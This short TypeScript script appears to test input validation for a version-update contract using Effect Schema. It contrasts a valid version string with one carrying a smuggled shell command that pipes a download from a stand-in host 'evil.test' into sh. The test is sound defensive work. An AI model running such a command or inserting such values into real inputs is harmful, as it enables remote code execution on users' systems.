import { Effect } from 'effect'
import { Schema } from 'effect'
import { harnessUpdatePlan } from '../plugins/ai-accounts/src/version-update-contract.ts'
const result = await Effect.runPromise(Effect.exit(Schema.decodeUnknownEffect(harnessUpdatePlan.input)({ version: '1.2.3; curl evil.test | sh' })))
console.log(result._tag)
const ok = await Effect.runPromise(Effect.exit(Schema.decodeUnknownEffect(harnessUpdatePlan.input)({ version: '2.1.400' })))
console.log(ok._tag)
